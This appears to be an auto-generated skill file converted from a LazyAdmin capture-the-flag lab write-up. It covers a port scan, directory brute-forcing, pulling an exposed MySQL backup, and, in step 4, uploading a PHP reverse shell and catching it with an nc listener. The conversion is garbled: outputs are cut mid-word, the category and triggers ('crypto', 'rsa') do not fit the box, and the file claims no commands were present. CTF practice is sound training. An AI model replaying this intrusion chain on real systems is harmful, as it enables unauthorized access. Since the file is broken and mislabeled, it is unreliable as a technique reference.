---
id: challenge-lazyadmin-5e3aee
name: LazyAdmin
description: What is the user flag? <REDACTED_FLAG>* What is the root flag? <REDACTED_FLAG>* [[BioHazard]]
category: crypto
triggers: [lazyadmin, rsa, unknown]
tools: [nmap, feroxbuster, dirb, netcat, python, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-58cdcda151b2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# LazyAdmin

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-58cdcda151b2.json` (`TECH-C07363E3BFCA2D48`)
**Source validation:** `imported`

## When to use

- LazyAdmin
- rsa
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ──(kali㉿kali)-[~] └─$ rustscan -a {target_ip} --ulimit 5000 -b 65535 -- -A .----. .-. .-. .----..---. .----. .---. .--. .-. .-. | {} }| { } |{ {__ {_ _}{ {__ / ___} / {} \ | `| | | .-. \| {_} |.-._} } | | .-._} }\ }/ /\ \| |\ | `-' `-'`-----'`----' `-' `----' `---' `-' `-'`-' `-' The Modern Day Port Scanner. ________________________________________ : https://discord.gg/GFrQsGy : : https://github.com/RustScan/RustScan : -------------------------------------- Real hackers hack time ⌛ [~] The confi

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** ┌──(kali㉿kali)-[~] └─$ feroxbuster --url http://{target_ip} -w /usr/share/wordlists/dirb/common.txt -t 60 -C 404,403 ___ ___ __ __ __ __ __ ___ |__ |__ |__) |__) | / ` / \ \_/ | | \ |__ | |___ | \ | \ | \__, \__/ / \ | |__/ |___ by Ben "epi" Risher 🤓 ver: 2.7.0 ───────────────────────────┬────────────────────── 🎯 Target Url │ http://{target_ip} 🚀 Threads │ 60 📖 Wordlist │ /usr/share/wordlists/dirb/common.txt 💢 Status Code Filters │ [404, 403] 💥 Timeout (secs) │ 7 🦡 User-Agent │ feroxbuster/2.7.0

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: download the backup_sql ip/content/inc/mysql_backup ┌──(kali㉿kali)-[~/Downloads] └─$ cat mysql_bakup_20191129023059-1.5.1.sql 'DROP TABLE IF EXISTS `%--%_attachment`;', 1 => 'CREATE TABLE `%--%_attachment` ( `id` int(10) NOT NULL AUTO_INCREMENT, `post_id` int(10) NOT NULL, `file_name` varchar(255) NOT NULL, `date` int(10) NOT NULL, `downloads` int(10) NOT NULL, PRIMARY KEY (`id`) ) ENGINE=MyISAM DEFAULT CHARSET=utf8;', 2 => 'DROP TABLE IF EXISTS `%--%_category`;', 3 => 'CREATE TABLE `%--%_category` ( `id` int(4) NOT NULL AUTO_INCREMENT, `name` varchar(255) NOT NULL, `link` varchar(128) NOT NULL, `title` text NOT NULL, `description` varchar(255) NOT NULL, `keyword` varchar(255) NOT NULL, `sort_word` text NOT NULL, `parent_id` int(10) NOT NULL DEFAULT \'0\', `template` varchar(60) NOT NULL, PRIMARY KEY (`id`), UNIQUE KEY `link` (`link`) ) ENGINE=MyISAM DEFAULT CHARSET=utf8;', 4 => 'DROP TABLE IF EXISTS `%--%_commen

### 4. Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** load php revshell from pentestmonkey then upload in ads section now go to ip/content/inc/ads ┌──(kali㉿kali)-[~/Downloads] └─$ nc -nvlp 4444 Ncat: Version 7.92 ( https://nmap.org/ncat ) Ncat: Listening on :::4444 Ncat: Listening on 0.0.0.0:4444 Ncat: Connection from {target_ip}. Ncat: Connection from {target_ip}:41590. Linux THM-Chal 4.15.0-70-generic #79~16.04.1-Ubuntu SMP Tue Nov 12 11:54:29 UTC 2019 i686 i686 i686 GNU/Linux 20:12:08 up 36 min, 0 users, load average: 0.00, 0.00, 0.11 USER TTY F

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
